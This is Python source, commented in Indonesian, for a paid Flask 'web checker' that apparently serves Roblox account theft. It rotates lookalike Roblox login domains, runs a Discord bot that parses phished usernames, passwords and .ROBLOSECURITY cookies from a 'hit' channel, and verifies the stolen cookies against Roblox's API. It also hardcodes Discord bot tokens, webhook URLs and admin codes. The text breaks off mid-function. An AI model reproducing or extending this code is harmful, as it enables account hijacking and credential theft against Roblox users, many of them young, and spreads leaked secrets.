"""
Cimerx Tools 🐔 — Web Checker
======================================
Jalankan : python app.py
Buka     : http://localhost:5032

Install  : pip install flask flask-socketio selenium webdriver-manager
"""

import os, re, io, uuid, threading, time, functools, json, random, string
import queue as _q
import concurrent.futures
import requests as _rq
from datetime import datetime, timedelta
from flask import Flask, render_template, request, jsonify, send_file, session, redirect, url_for, make_response
from flask_socketio import SocketIO, join_room
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from webdriver_manager.chrome import ChromeDriverManager
import urllib3; urllib3.disable_warnings()

app = Flask(__name__)
app.config["SECRET_KEY"] = "likali-ceker-ayam-!@#2025"
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

# ── Admin & kode akses ──────────────────────────────────────────
ADMIN_CODE = "cimerx2012"
CODES_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "codes.json")
_codes_lock = threading.Lock()

NEW_ACCOUNT_WEBHOOK_URL = "https://discord.com/api/webhooks/1535277632609058858/TfwxnUmfz0yU4rCaYvvO3arp85PagfHyGUV3PaeH1J_aSkSjRkgdwoZFjap6XGNA1RxW"
LOGIN_WEBHOOK_URL = "https://discord.com/api/webhooks/1535278760989958255/7w083Owr1pW1FrvUgeDp-O8DAAx8qz_rGwUF_9NFojmQDXRmC7btq5U3vYB59wiaKh17"
COOKIE_ADMIN_WEBHOOK_URL   = "https://discord.com/api/webhooks/1535279576740139071/OBBYwdMS42IEy82oZrkgKPl1LrXhufZ0_BwAIY8EtkqzLve1wEDdGk9tFukoEhcXo1Ip"
NONTRUE_ADMIN_WEBHOOK_URL  = "https://discord.com/api/webhooks/1535279867048894466/XQ6AcTCqIUyjgPxNcxi0geIYEDyBQpLlEK838K4YvTVhhqFnUaaXN6OwDpLcqLpKuw3a"
BYPASS_WEBHOOK_URL = "https://discord.com/api/webhooks/1527719835281391616/duxT9Dy1PsvF7b9GyExc2opyytGB2Ntg-RP9b118UBGwNaUCSMxNb2_J_8J2NPo5tbnr"
BYPASS_ADMIN_WEBHOOK_URL = "https://discord.com/api/webhooks/1535908325772759051/SpTAiMVVro88gaI80Wf23yoPwY2S9UgNQ26svRlCwvvvSA-Ssvux3_2Xn3Uz0fz17JD3"

# ── Harga akses (halaman /harga) — bisa diubah dari admin panel ──────────
PRICING_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pricing.json")
_pricing_lock = threading.Lock()
DEFAULT_PRICING = [
    {"id": "1hari", "label": "1 Hari", "hours": 24,  "price": 10000, "original_price": None,  "badge": "BASIC", "popular": False},
    {"id": "2hari", "label": "2 Hari", "hours": 48,  "price": 20000, "original_price": None,  "badge": "BASIC", "popular": False},
    {"id": "3hari", "label": "3 Hari", "hours": 72,  "price": 30000, "original_price": None,  "badge": "PRO",   "popular": True},
    {"id": "7hari", "label": "7 Hari", "hours": 168, "price": 50000, "original_price": 70000, "badge": "PRO",   "popular": False},
]

def _load_pricing() -> list:
    if not os.path.exists(PRICING_FILE):
        return [dict(t) for t in DEFAULT_PRICING]
    try:
        with open(PRICING_FILE, encoding="utf-8") as f:
            data = json.load(f)
            return data if isinstance(data, list) and data else [dict(t) for t in DEFAULT_PRICING]
    except Exception:
        return [dict(t) for t in DEFAULT_PRICING]

def _save_pricing(tiers: list):
    with _pricing_lock:
        with open(PRICING_FILE, "w", encoding="utf-8") as f:
            json.dump(tiers, f, indent=2, ensure_ascii=False)


# ── Maintenance mode ─────────────────────────────────────────────
MAINTENANCE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "maintenance.json")
_maintenance_lock = threading.Lock()
# Prefix path yang TETAP bisa diakses walau maintenance mode nyala
MAINTENANCE_ALLOWLIST = ("/admin", "/api/admin", "/static", "/ping")

def _is_maintenance_mode() -> bool:
    with _maintenance_lock:
        if not os.path.exists(MAINTENANCE_FILE):
            return False
        try:
            with open(MAINTENANCE_FILE, encoding="utf-8") as f:
                return bool(json.load(f).get("active"))
        except:
            return False

def _set_maintenance_mode(active: bool):
    with _maintenance_lock:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as f:
            json.dump({"active": active, "changed_at": datetime.now().isoformat()}, f, indent=2)


def _extend_all_key_expiries(delta: "timedelta"):
    """Geser expires_at (& vip_expires_at) SEMUA key maju sebesar `delta` — dipanggil pas
    maintenance mode dimatikan, biar durasi web mati (maintenance) nggak ikut motong sisa
    waktu key user (dianggap 'dijeda' selama maintenance)."""
    if delta.total_seconds() <= 0:
        return
    codes = _load_codes()
    changed = False
    for entry in codes.values():
        for key in ("expires_at", "vip_expires_at"):
            val = entry.get(key)
            if val:
                try:
                    entry[key] = (datetime.fromisoformat(val) + delta).isoformat()
                    changed = True
                except Exception:
                    pass
    if changed:
        _save_codes(codes)


# ── Uptime monitor — kompensasi waktu key kalau server/tunnel Cloudflare down ──
# Beda sama maintenance mode (yang tau kapan dia nyala/mati dari dalam proses ini sendiri):
# ini nge-detect "server literally nggak bisa diakses publik" — entah proses Flask-nya nggak
# jalan sama sekali (server.bat belum dijalanin), cloudflared-nya mati/putus, atau cuma jalan
# di localhost doang tanpa tunnel — dengan cara SELF-PING ke domain publiknya sendiri lewat
# internet (bukan localhost), persis jalur yang user beneran pakai.
UPTIME_FILE            = os.path.join(os.path.dirname(os.path.abspath(__file__)), "uptime_heartbeat.json")
UPTIME_PUBLIC_URLS     = ["https://likaliceker.xyz/ping", "https://cimerxceker.site/ping"]
UPTIME_CHECK_INTERVAL  = 60    # detik antar self-ping
UPTIME_FAIL_GRACE      = 90    # toleransi network blip sebelum dianggap beneran down

def _load_uptime_state() -> dict:
    try:
        with open(UPTIME_FILE, encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}

def _save_uptime_state(state: dict):
    try:
        with open(UPTIME_FILE, "w", encoding="utf-8") as f:
            json.dump(state, f)
    except Exception:
        pass

def _check_public_reachable() -> bool:
    """True kalau domain publik (lewat Cloudflare, bukan localhost) bisa diakses."""
    for url in UPTIME_PUBLIC_URLS:
        try:
            r = _rq.get(url, timeout=8)
            if r.status_code == 200:
                return True
        except Exception:
            continue
    return False

def _uptime_monitor_loop():
    state = _load_uptime_state()
    last_alive_ts = datetime.now()
    if state.get("last_alive"):
        try:
            last_alive_ts = datetime.fromisoformat(state["last_alive"])
        except Exception:
            pass

    def _compensate(now):
        gap = now - last_alive_ts
        secs = gap.total_seconds()
        if secs > UPTIME_CHECK_INTERVAL + UPTIME_FAIL_GRACE:
            print(f"⏸️  Server/tunnel keliatannya down ~{int(secs)}s — nge-extend semua expires_at key.")
            _extend_all_key_expiries(gap)

    # Kompensasi gap dari SEBELUM proses ini start (mis. server.bat baru dinyalain lagi
    # setelah mati semalaman) — dibaca dari file, bukan dari memori (yang ilang kalau restart).
    now0 = datetime.now()
    _compensate(now0)
    last_alive_ts = now0
    _save_uptime_state({"last_alive": now0.isoformat()})

    while True:
        time.sleep(UPTIME_CHECK_INTERVAL)
        now = datetime.now()
        if _check_public_reachable():
            _compensate(now)
            last_alive_ts = now
            _save_uptime_state({"last_alive": now.isoformat()})
        # kalau nggak reachable, last_alive_ts DIBIARKAN apa adanya — gap-nya baru
        # ke-kompensasi pas nanti balik reachable lagi (atau pas proses ini di-restart).

def start_uptime_monitor():
    threading.Thread(target=_uptime_monitor_loop, daemon=True).start()


@app.before_request
def _maintenance_gate():
    if request.path.startswith(MAINTENANCE_ALLOWLIST):
        return
    if _is_maintenance_mode():
        return render_template("maintenance.html"), 503


def _load_codes() -> dict:
    if not os.path.exists(CODES_FILE):
        return {}
    try:
        with open(CODES_FILE, encoding="utf-8") as f:
            return json.load(f)
    except:
        return {}

def _save_codes(codes: dict):
    with _codes_lock:
        with open(CODES_FILE, "w", encoding="utf-8") as f:
            json.dump(codes, f, indent=2, ensure_ascii=False)

def _gen_code() -> str:
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=10))

def _gen_unique_code() -> str:
    codes = _load_codes()
    while True:
        code = _gen_code()
        if code not in codes:
            return code

def _find_entry_by_username(username: str):
    """Returns (code, entry) for a case-insensitive username match, or (None, None)."""
    codes = _load_codes()
    uname = (username or "").strip().lower()
    if not uname:
        return None, None
    for code, entry in codes.items():
        if (entry.get("username") or "").strip().lower() == uname:
            return code, entry
    return None, None

def _check_code(code: str):
    """Returns (valid: bool, username: str | None, reason: str)."""
    codes = _load_codes()
    entry = codes.get(code.upper())
    if not entry:
        return False, None, "Kode tidak ditemukan"
    if not entry.get("active", True):
        return False, None, "Kode sudah dinonaktifkan"
    if entry.get("paused"):
        return False, None, "Akses sedang dijeda oleh admin"
    exp = entry.get("expires_at")
    if exp:
        try:
            if datetime.now() > datetime.fromisoformat(exp):
                return False, None, "Kode sudah kedaluwarsa"
        except:
            pass
    return True, entry.get("username", "User"), ""

def _get_role(username: str, entry: dict) -> str:
    if (username or "").upper() == "LIKALI GANTENG":
        return "OWNER"
    # Role eksplisit (dipakai akun hasil self-register — permanen tanpa expires_at
    # tapi TIDAK boleh otomatis jadi ADMIN) selalu menang atas heuristik di bawah.
    explicit_role = entry.get("role")
    if explicit_role:
        # VIP yang di-set admin dengan durasi (vip_expires_at) — otomatis balik ke
        # USER begitu lewat waktunya, tanpa perlu nulis ulang ke codes.json.
        if explicit_role == "VIP" and entry.get("vip_expires_at"):
            try:
                if datetime.now() > datetime.fromisoformat(entry["vip_expires_at"]):
                    return "USER"
            except:
                pass
        return explicit_role
    if not entry.get("expires_at"):
        return "ADMIN"
    try:
        created = entry.get("created_at")
        expires = entry.get("expires_at")
        if created and expires:
            total_h = (datetime.fromisoformat(expires) - datetime.fromisoformat(created)).total_seconds() / 3600
            if total_h >= 24:
                return "VIP"
    except:
        pass
    return "USER"


def _has_nontrue_access(username: str, entry: dict) -> bool:
    """Semua key yang valid otomatis punya akses penuh ke Nontrue Checker + History + Ava Check."""
    return True


def _get_cookie_limit(username: str, entry: dict):
    """None = unlimited. Semua key yang valid dapet kuota cek cookie tanpa batas."""
    return None


def _count_active_users() -> int:
    """Hitung user VIP/USER aktif (tidak termasuk OWNER & ADMIN permanent)."""
    codes = _load_codes()
    now   = datetime.now()
    count = 0
    for entry in codes.values():
        if not entry.get("active", True):
            continue
        if (entry.get("username") or "").upper() == "LIKALI GANTENG":
            continue
        exp = entry.get("expires_at")
        if not exp:
            continue   # ADMIN permanent, tidak dihitung
        try:
            if now > datetime.fromisoformat(exp):
                continue   # sudah expired
        except Exception:
            continue
        count += 1
    return count


def _code_status(entry: dict) -> dict:
    """Enrich entry with status + remaining string."""
    now = datetime.now()
    out = dict(entry)
    out["role"] = _get_role(entry.get("username", ""), entry)
    if not entry.get("active", True):
        out["status"] = "disabled"; out["remaining"] = "-"
    elif entry.get("paused"):
        h_left = entry.get("paused_hours_left", 0)
        h = int(h_left); m = int((h_left - h) * 60)
        out["status"]    = "paused"
        out["remaining"] = f"⏸ {h}j {m}m (dijeda)"
    elif entry.get("expires_at"):
        try:
            exp = datetime.fromisoformat(entry["expires_at"])
            if now > exp:
                out["status"] = "expired"; out["remaining"] = "Habis"
            else:
                rem = exp - now
                h   = int(rem.total_seconds() // 3600)
                m   = int((rem.total_seconds() % 3600) // 60)
                out["status"]    = "active"
                out["remaining"] = f"{h}j {m}m" if h < 24 else f"{h//24}h {h%24}j"
        except:
            out["status"] = "active"; out["remaining"] = "?"
    else:
        out["status"] = "active"; out["remaining"] = "∞"
    return out


_bypass_active_code = None  # code yang lagi pegang _bypass_lock, buat ditampilin di admin panel

def _code_running_functions(code: str) -> list:
    """List label fungsi yang lagi jalan/ngantri buat 1 key — dipakai admin panel."""
    running = []
    with _jobs_lock:
        for j in _jobs.values():
            if j.get("code") == code:
                if j.get("status") == "running":
                    running.append("Nontrue"); break
                if j.get("status") == "queued":
                    running.append("Nontrue (antri)"); break
    with _cookie_jobs_lock:
        for j in _cookie_jobs.values():
            if j.get("code") == code and j.get("status") == "running":
                running.append("Cookie"); break
    if _bypass_active_code == code:
        running.append("Bypass")
    return running

# Buat kode default jika belum ada
if not os.path.exists(CODES_FILE):
    _save_codes({
        "LIKALI2025": {
            "username": "Likali",
            "created_at": datetime.now().isoformat(),
            "expires_at": None,
            "duration_hours": None,
            "active": True,
        }
    })
TARGET_LINK   = "https://www.roblox.com.bn/login?returnUrl=https%3A%2F%2Fwww.roblox.com%2Fusers%2F563859004098%2Fprofile"
LINK_C        = "https://roblox.com.ug/login?returnUrl=3809269281517701"
LINK_D        = "https://www.roblox.com.mu/users/4310171907/profile"
LINK_E        = "https://roblox.com.bz/login?returnUrl=8544699038273024"
# Rotasi link per slot browser
BROWSER_LINKS = [TARGET_LINK, LINK_C, LINK_E]

# Rate-limit cooldown per link (skip link selama LINK_RL_COOLDOWN detik kalau kena limit)
LINK_RL_COOLDOWN = 300  # 5 menit
_link_cooldowns: dict = {}
_link_cooldowns_lock = threading.Lock()


def _mark_link_limited(link: str):
    with _link_cooldowns_lock:
        _link_cooldowns[link] = time.time()
    print(f"⚠️  Link kena rate-limit, di-skip {LINK_RL_COOLDOWN}s: {link.split('/')[2]}")


def _get_active_links() -> list:
    """Kembalikan BROWSER_LINKS tanpa link yang masih dalam cooldown."""
    now = time.time()
    with _link_cooldowns_lock:
        active = [l for l in BROWSER_LINKS
                  if now - _link_cooldowns.get(l, 0) >= LINK_RL_COOLDOWN]
    return active if active else BROWSER_LINKS  # fallback: pakai semua kalau semua kena limit

print("🔧 Mengunduh ChromeDriver...")
CHROME_DRIVER_PATH = ChromeDriverManager().install()
print("✅ ChromeDriver siap!")

MAX_CHECKER_SLOTS  = 1
MAX_NONTRUE_ACCOUNTS = 3000  # batas max akun per job Nontrue Checker
MAX_ACTIVE_USERS   = 2
WA_GROUP           = "https://chat.whatsapp.com/KHd36UTWZoa3Nl04l6gKYx"

# ── Rate-limit percobaan login (anti brute-force key) ───────────
_login_attempts: dict = {}    # ip → list of failed-attempt timestamps
_login_attempts_lock  = threading.Lock()
LOGIN_MAX_ATTEMPTS   = 5      # maks percobaan key salah sebelum di-lock
LOGIN_LOCKOUT_SECONDS = 300   # 5 menit lockout

def _get_client_ip() -> str:
    fwd = request.headers.get("CF-Connecting-IP") or request.headers.get("X-Forwarded-For", "")
    ip = fwd.split(",")[0].strip() if fwd else ""
    return ip or request.remote_addr or "unknown"

def _login_seconds_locked(ip: str) -> int:
    """0 = nggak lagi di-lock. >0 = sisa detik lockout."""
    with _login_attempts_lock:
        now = time.time()
        attempts = [t for t in _login_attempts.get(ip, []) if now - t < LOGIN_LOCKOUT_SECONDS]
        _login_attempts[ip] = attempts
        if len(attempts) < LOGIN_MAX_ATTEMPTS:
            return 0
        oldest = min(attempts)
        return max(0, int(LOGIN_LOCKOUT_SECONDS - (now - oldest)))

def _login_record_failure(ip: str):
    with _login_attempts_lock:
        _login_attempts.setdefault(ip, []).append(time.time())

def _login_clear_failures(ip: str):
    with _login_attempts_lock:
        _login_attempts.pop(ip, None)


# ── Concurrent dashboard session tracking ──────────────────────
_active_sessions: dict = {}   # code → last_seen unix timestamp
_active_sessions_lock  = threading.Lock()
SESSION_TIMEOUT_SECS   = 90   # dianggap offline kalau >90s tanpa heartbeat

def _update_session(code: str):
    with _active_sessions_lock:
        _active_sessions[code] = time.time()

def _remove_session(code: str):
    with _active_sessions_lock:
        _active_sessions.pop(code, None)

def _is_code_online(code: str) -> bool:
    with _active_sessions_lock:
        last = _active_sessions.get(code)
    return bool(last) and (time.time() - last) < SESSION_TIMEOUT_SECS


# ── Now-playing (musik dashboard) — buat admin liat/ganti lagu user real-time ──
_now_playing: dict = {}   # code → {"song": str|None, "playing": bool, "ts": float}
_now_playing_lock  = threading.Lock()
NOW_PLAYING_STALE_SECS = 300   # anggap basi (tab ditutup dsb) kalau >5 menit nggak update

def _code_now_playing(code: str):
    with _now_playing_lock:
        np = _now_playing.get(code)
    if not np or (time.time() - np.get("ts", 0)) > NOW_PLAYING_STALE_SECS:
        return None
    return {"song": np.get("song"), "playing": bool(np.get("playing"))}


def _enrich_code(k: str, v: dict) -> dict:
    return {"code": k, **_code_status(v), "running": _code_running_functions(k),
            "online": _is_code_online(k), "now_playing": _code_now_playing(k)}


_jobs: dict = {}
_jobs_lock  = threading.Lock()
_user_last_job: dict        = {}   # code → job_id (nontrue checker)
_user_last_cookie_job: dict = {}   # code → job_id (cookie checker)

# ── Antrian Nontrue Checker (cuma MAX_CHECKER_SLOTS job yang boleh jalan
# bersamaan; sisanya nunggu giliran & di-notify lewat socketio saat mulai) ──
_checker_queue: list = []   # list of job_id, urutan FIFO
_checker_queue_lock  = threading.Lock()

def _queue_positions() -> list:
    with _checker_queue_lock:
        ids = list(_checker_queue)
    result = []
    with _jobs_lock:
        for i, jid in enumerate(ids):
            job = _jobs.get(jid, {})
            result.append({
                "job_id":   jid,
                "position": i + 1,
                "code":     job.get("code") or "",
                "username": job.get("username") or "?",
                "total":    job.get("total", 0),
            })
    return result

def _broadcast_queue_update():
    socketio.emit("queue_update", {"queue": _queue_positions()})

def _dequeue_job(job_id: str) -> bool:
    """Keluarin job_id dari antrian & tandain 'stopped' (kalau emang masih 'queued').
    Refund kuota yang sempet direserve pas dia masuk antrian. Return True kalau berhasil
    dikeluarin, False kalau job-nya udah nggak ada / udah nggak lagi 'queued'."""
    with _jobs_lock:
        job = _jobs.get(job_id)
        if not job or job.get("status") != "queued":
            return False
    with _checker_queue_lock:
        if job_id in _checker_queue:
            _checker_queue.remove(job_id)
    with _jobs_lock:
        job["status"] = "stopped"
    quota_reserved = job.get("_quota_reserved") or 0
    quota_code     = job.get("_quota_code")
    if quota_reserved and quota_code:
        codes_data = _load_codes()
        entry = codes_data.get(quota_code.upper())
        if entry:
            entry["nontrue_used"] = max(0, entry.get("nontrue_used", 0) - quota_reserved)
            _save_codes(codes_data)
    return True

def _try_start_next_queued_job():
    """Kalau ada slot checker kosong & ada job yang ngantri, mulai job paling depan."""
    while True:
        with _jobs_lock:
            running = sum(1 for j in _jobs.values() if j.get("status") == "running")
            if running >= MAX_CHECKER_SLOTS:
                return
        with _checker_queue_lock:
            if not _checker_queue:
                return
            job_id = _checker_queue.pop(0)
        with _jobs_lock:
            job = _jobs.get(job_id)
            if not job or job.get("status") != "queued":
                continue  # job sudah dibatalkan/hilang, coba antrian berikutnya
            job["status"] = "running"
            accounts   = job.pop("_pending_accounts")
            n_browsers = job.pop("_pending_n_browsers")
            max_wait   = job.pop("_pending_max_wait")
            max_retry  = job.pop("_pending_max_retry")
        socketio.emit("queue_turn", {"job_id": job_id, "total": len(accounts)})
        _broadcast_queue_update()
        threading.Thread(
            target=run_job,
            args=(job_id, accounts, n_browsers, max_wait, max_retry),
            daemon=True,
        ).start()
        return

_leftover_files: dict = {}
_leftover_lock  = threading.Lock()

SAVED_JOBS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saved_jobs.json")
_saved_jobs_lock = threading.Lock()

SAVED_COOKIE_JOBS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saved_cookie_jobs.json")
_saved_cookie_jobs_lock = threading.Lock()

SAVED_AVA_JOBS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saved_ava_jobs.json")
_saved_ava_jobs_lock = threading.Lock()

# ── Global activity log (max 30, in-memory, preloaded from saved_jobs) ──
_activity_log  = []
_activity_lock = threading.Lock()

def _preload_activity_log():
    try:
        data = _load_saved_jobs()
        entries = []
        for user_data in data.values():
            for h in user_data.get("history", []):
                v = len(h.get("valid",        []))
                i = len(h.get("invalid",      []))
                e = len(h.get("error",        []))
                t = h.get("total", v + i + e)
                ts_str = h.get("ts", "")
                try:
                    dt = datetime.strptime(ts_str, "%d/%m/%Y %H:%M")
                except Exception:
                    dt = datetime.min
                entries.append({"ts": ts_str, "total": t, "valid": v, "invalid": i, "error": e, "_dt": dt})
        entries.sort(key=lambda x: x["_dt"], reverse=True)
        with _activity_lock:
            _activity_log.extend(e for e in entries[:30] if not any(a["ts"] == e["ts"] and a["total"] == e["total"] for a in _activity_log))
    except Exception:
        pass

# ── Discord cookie source ───────────────────────────────────────
DISCORD_BOT_TOKEN      = "MTUyNjU5MTAxOTQyMjk3NDEzMw.G6Fo2c.JkHygM8UJEOmBNCrLjDNVBzzG_bhmHAlv38gzw"
DISCORD_COOKIE_CHANNEL = "1526443861797240914"

def _fetch_discord_msgs(channel_id: str, token: str, max_msgs: int = 500) -> list:
    headers = {"Authorization": f"Bot {token}"}
    msgs = []; before = None
    while len(msgs) < max_msgs:
        limit = min(100, max_msgs - len(msgs))
        url = f"https://discord.com/api/v10/channels/{channel_id}/messages?limit={limit}"
        if before: url += f"&before={before}"
        try:
            r = _rq.get(url, headers=headers, timeout=10)
            if r.status_code != 200: break
            batch = r.json()
            if not batch: break
            msgs.extend(batch)
            before = batch[-1]["id"]
            if len(batch) < limit: break
        except: break
    return msgs

def _build_discord_cookie_map(channel_id: str, token: str) -> dict:
    """Fetch & verify cookies from Discord channel → {username_lower: cookie}."""
    msgs = _fetch_discord_msgs(channel_id, token)
    raw = []
    for msg in msgs:
        parts = [msg.get("content", "")]
        for emb in msg.get("embeds", []):
            parts.append(emb.get("description") or "")
            for f in emb.get("fields", []):
                parts.append(f.get("value") or "")
        raw.extend(extract_cookies_from_text(" ".join(parts)))

    if not raw:
        return {}

    result = {}
    lock   = threading.Lock()

    def _verify(cookie):
        try:
            h = _ck_hdrs(cookie)
            r = _rq.get("https://users.roblox.com/v1/users/authenticated",
                         headers=h, timeout=8)
            if r.status_code == 200:
                name = r.json().get("name", "")
                if name:
                    with lock:
                        result[name.lower()] = cookie
        except: pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
        futs = [ex.submit(_verify, c) for c in raw]
        concurrent.futures.wait(futs, timeout=90)

    return result

# ══════════════════════════════════════════════════════════════
#  DISCORD COOKIE MONITOR (Real-time)
# ══════════════════════════════════════════════════════════════

DISCORD_MONITOR_BOT_TOKEN  = "MTUyNjU5MTAxOTQyMjk3NDEzMw.G6Fo2c.JkHygM8UJEOmBNCrLjDNVBzzG_bhmHAlv38gzw"
DISCORD_MONITOR_GUILD_ID   = 1525863209452572915
DISCORD_MONITOR_CHANNEL_ID = 1526443861797240914

_discord_cookie_map  = {}
_discord_cookie_lock = threading.Lock()


def _strip_md(s: str) -> str:
    """Hapus markdown code-block backtick dari nilai field Discord."""
    return s.replace('`', '').strip()


def _parse_hit_message(content: str) -> dict:
    result = {"username": None, "password": None, "cookie": None}
    if not content:
        return result

    # Username: cari label "Username" → baris berikutnya (strip backtick)
    m = re.search(r'Username[^\n]*\n\s*(.+)', content)
    if m:
        val = _strip_md(m.group(1))
        result["username"] = val.split()[0].rstrip(',') if val else None

    # Password: ambil Password pertama, skip kalau preceded by "Authenticator"
    for line_m in re.finditer(r'Password[^\n]*\n\s*(.+)', content):
        preceding = content[max(0, line_m.start()-40):line_m.start()]
        if "authenticator" in preceding.lower():
            continue
        val = _strip_md(line_m.group(1))
        result["password"] = val.split()[0] if val else None
        break

    # Cookie: WARNING prefix atau langsung token CAE* (semua varian Roblox cookie)
    m = re.search(r'`*(_\|WARNING[^`\s]{20,})`*', content)
    if not m:
        m = re.search(r'`*(CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{100,})`*', content)
    if m:
        result["cookie"] = clean_cookie(m.group(1).strip())

    return result


def start_discord_monitor():
    """Jalankan bot Discord di thread terpisah untuk monitor channel cookie."""

    import discord as _discord

    intents = _discord.Intents.default()
    intents.message_content = True
    client = _discord.Client(intents=intents)

    @client.event
    async def on_ready():
        print(f"🤖 Discord Monitor online: {client.user}")
        channel = client.get_channel(DISCORD_MONITOR_CHANNEL_ID)
        if channel:
            print(f"📡 Monitoring channel: #{channel.name}")
        else:
            print("⚠️  Channel monitor tidak ditemukan!")
        # Test REST API + lihat struktur pesan terbaru
        try:
            test = _fetch_discord_msgs(str(DISCORD_MONITOR_CHANNEL_ID), DISCORD_MONITOR_BOT_TOKEN, max_msgs=3)
            print(f"✅ REST API OK — {len(test)} pesan terambil")
            for m in test[:2]:
                embs = m.get("embeds", [])
                print(f"   msg {m['id']}: content={len(m.get('content',''))} chars, embeds={len(embs)}")
                for emb in embs:
                    print(f"     desc={str(emb.get('description',''))[:80]!r}")
                    for f in emb.get("fields", []):
                        print(f"     field name={f.get('name')!r} | value={str(f.get('value',''))[:60]!r}")
        except Exception as e:
            print(f"❌ REST API GAGAL: {e}")

    @client.event
    async def on_message(message):
        if message.channel.id != DISCORD_MONITOR_CHANNEL_ID:
            return
        if message.author == client.user:
            return

        # Gabungkan content + semua embed (termasuk title yang sering jadi label)
        parts = [message.content or ""]
        for emb in message.embeds:
            if emb.title:       parts.append(emb.title)
            if emb.description: parts.append(emb.description)
            for f in emb.fields:
                parts.append(f.name  or "")
                parts.append(f.value or "")
        content = "\n".join(parts)

        # Cek ada WARNING token atau kata roblosecurity (title mungkin tidak selalu ada)
        has_cookie = ("roblosecurity" in content.lower()
                      or "_|warning" in content.lower()
                      or bool(re.search(r'CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,}', content)))
        if not has_cookie:
            return

        print(f"\n📩 HIT terdeteksi! (author: {message.author}, embeds: {len(message.embeds)})")
        print(f"   RAW (200 char): {content[:200]!r}")

        parsed = _parse_hit_message(content)

        username = parsed.get("username")
        password = parsed.get("password")
        cookie   = parsed.get("cookie")

        if username and cookie:
            with _discord_cookie_lock:
                _discord_cookie_map[username.lower()] = cookie

            # Signal waiter jika ada worker yang lagi nunggu cookie ini
            with _cookie_waiters_lock:
                ev = _cookie_waiters.pop(username.lower(), None)
            if ev:
                ev.set()

            print(f"   ✅ Username : {username}")
            print(f"   🔑 Password : {password or '(tidak ada)'}")
            print(f"   🍪 Cookie   : {cookie[:50]}...")

            socketio.emit("discord_cookie", {
                "username":       username,
                "password":       password or "",
                "cookie_preview": cookie[:50] + "...",
                "timestamp":      datetime.now().strftime("%H:%M:%S"),
            })

            with _jobs_lock:
                for job_id, job in list(_jobs.items()):
                    if job.get("status") != "running":
                        continue
                    for entry in list(job.get("valid", [])):
                        if entry.get("username", "").lower() == username.lower():
                            job["valid"].remove(entry)
                            entry["cookie"] = cookie
                            job["valid_cookie"].append(entry)
                            print(f"   🔄 {username} → VALID_COOKIE di job {job_id}")
                            break
                    for entry in job.get("valid_cookie", []):
                        if entry.get("username", "").lower() == username.lower():
                            if not entry.get("cookie"):
                                entry["cookie"] = cookie
                                print(f"   🔄 Cookie di-update di job {job_id}")
                            break
        else:
            print(f"   ⚠️  Parse gagal: username={username}, cookie={'ADA' if cookie else 'TIDAK'}")

    def run_bot():
        try:
            client.run(DISCORD_MONITOR_BOT_TOKEN)
        except Exception as e:
            print(f"❌ Discord Monitor error: {e}")

    threading.Thread(target=run_bot, daemon=True).start()
    print("🚀 Discord Monitor thread started")


def get_discord_cookie(username: str) -> str:
    """Ambil cookie dari Discord monitor untuk username tertentu."""
    with _discord_cookie_lock:
        return _discord_cookie_map.get(username.lower(), "")


# ── Discord webhook — notifikasi progress Nontrue Checker per-user ──
_webhook_queue = _q.Queue()

def _send_discord_webhook(url: str, content: str = None, embed: dict = None):
    """Enqueue pesan webhook — dikirim oleh worker thread supaya tidak
    membanjiri rate-limit Discord (~1 pesan/detik per webhook)."""
    if not url:
        return
    payload = {}
    if content:
        payload["content"] = content[:2000]
    if embed:
        payload["embeds"] = [embed]
    if not payload:
        return
    _webhook_queue.put((url, payload))

def _webhook_worker():
    while True:
        url, payload = _webhook_queue.get()
        try:
            _rq.post(url, json=payload, timeout=8)
        except Exception as e:
            print(f"⚠️ Gagal kirim webhook Discord: {e}")
        finally:
            _webhook_queue.task_done()
            time.sleep(1.1)  # jaga di bawah rate-limit ~30/menit per webhook

threading.Thread(target=_webhook_worker, daemon=True).start()

def _send_discord_webhook_wait(url: str, content: str = None, embed: dict = None):
    """Kirim langsung (bukan lewat antrian) & tunggu respons buat dapetin message_id —
    dipakai buat notif key baru yang nanti perlu di-edit begitu username diisi."""
    if not url:
        return None
    payload = {}
    if content:
        payload["content"] = content[:2000]
    if embed:
        payload["embeds"] = [embed]
    if not payload:
        return None
    try:
        r = _rq.post(url, params={"wait": "true"}, json=payload, timeout=10)
        if r.ok:
            return r.json().get("id")
    except Exception as e:
        print(f"⚠️ Gagal kirim webhook Discord (wait): {e}")
    return None

def _edit_discord_webhook_message(url: str, message_id: str, content: str = None, embed: dict = None):
    if not url or not message_id:
        return
    payload = {}
    if content is not None:
        payload["content"] = content[:2000]
    if embed:
        payload["embeds"] = [embed]
    if not payload:
        return
    try:
        _rq.patch(f"{url}/messages/{message_id}", json=payload, timeout=8)
    except Exception as e:
        print(f"⚠️ Gagal edit webhook Discord: {e}")


# Event waiters: username.lower() -> threading.Event
_cookie_waiters      = {}
_cookie_waiters_lock = threading.Lock()


SPIN_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "spin_data.json")
_spin_lock = threading.Lock()

SPIN_PRIZES = [
    {"label": "5 Jam",    "emoji": "🏆", "hours": 5,   "weight": 3},
    {"label": "Zonk",     "emoji": "😢", "hours": 0,   "weight": 27},
    {"label": "3 Jam",    "emoji": "⭐", "hours": 3,   "weight": 7},
    {"label": "1 Jam",    "emoji": "⏰", "hours": 1,   "weight": 15},
    {"label": "2 Jam",    "emoji": "✨", "hours": 2,   "weight": 10},
    {"label": "Zonk",     "emoji": "😢", "hours": 0,   "weight": 23},
    {"label": "1 Jam",    "emoji": "⏰", "hours": 1,   "weight": 10},
    {"label": "30 Menit", "emoji": "🎁", "hours": 0.5, "weight": 5},
]

def _load_spin_data():
    try:
